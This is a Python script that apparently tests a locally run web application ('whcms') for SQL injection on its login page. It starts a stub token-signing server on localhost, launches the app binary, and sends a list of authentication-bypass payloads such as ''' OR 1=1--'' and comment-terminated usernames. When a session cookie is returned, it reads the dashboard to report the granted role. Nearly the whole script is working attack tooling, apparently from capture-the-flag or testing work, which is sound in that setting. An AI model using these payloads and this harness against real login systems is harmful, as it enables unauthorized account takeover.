import os, subprocess, time, requests, threading, json, socketserver, http.server, urllib.parse
base='/tmp/whcmsdummy'; root=os.path.abspath('work/dist/dist'); port=18083; signer_port=19103
class H(http.server.BaseHTTPRequestHandler):
 def do_POST(self):
  self.rfile.read(int(self.headers.get('content-length','0') or 0)); data=b'{"token":"FAKE.TOKEN"}'; self.send_response(200); self.send_header('content-type','application/json'); self.send_header('content-length',str(len(data))); self.end_headers(); self.wfile.write(data)
 def log_message(self,*a): pass
srv=socketserver.TCPServer(('127.0.0.1',signer_port),H); threading.Thread(target=srv.serve_forever,daemon=True).start()
log=open('/tmp/whcmsdummy/web_sqli.log','wb')
env=os.environ.copy(); env.update(dict(APP_ROOT=root, DATA_DIR=base+'/data', CONFIG_DIR=base+'/config', LOG_DIR=base+'/logs', UPLOAD_DIR=base+'/uploads', DB_PATH=base+'/data/whcms.sqlite', PUBLIC_KEY_PATH=base+'/config/uov_public.bin', PRIVATE_KEY_PATH=base+'/run/uov_private.json', SIGNER_SECRET_PATH=base+'/run/signer_secret', SIGNER_URL=f'http://127.0.0.1:{signer_port}', HTTP_PORT=str(port), SIGNER_PORT=str(signer_port), WS_SOCKET_PATH=base+'/run/whws.sock'))
p=subprocess.Popen([root+'/bin/whcms-web'],env=env,stdout=log,stderr=subprocess.STDOUT)
for _ in range(50):
 try: requests.get(f'http://127.0.0.1:{port}/',timeout=.2); break
 except: time.sleep(.1)
payloads=[
 ("whale'--",'x'),("whale' --",'x'),("whale'/*",'x'),("' OR 1=1--",'x'),("' OR username='whale'--",'x'),("whale\"--",'x'),("whale' OR '1'='1",'x'),("admin",'x'),("whale",'whalepw')]
for u,pw in payloads:
 s=requests.Session(); r=s.get(f'http://127.0.0.1:{port}/login',params={'username':u,'password':pw},allow_redirects=False)
 print(repr(u),r.status_code,r.headers.get('set-cookie'),r.headers.get('location'),r.text[:100].replace('\n',' '))
 if r.headers.get('set-cookie'):
  d=s.get(f'http://127.0.0.1:{port}/dashboard').text
  import re
  print(' roleline',re.search(r'<span>([^<]+)</span>',d).group(1) if re.search(r'<span>([^<]+)</span>',d) else '?')
p.terminate(); p.wait(); srv.shutdown(); log.close(); print(open('/tmp/whcmsdummy/web_sqli.log','rb').read().decode(errors='replace')[:2000])
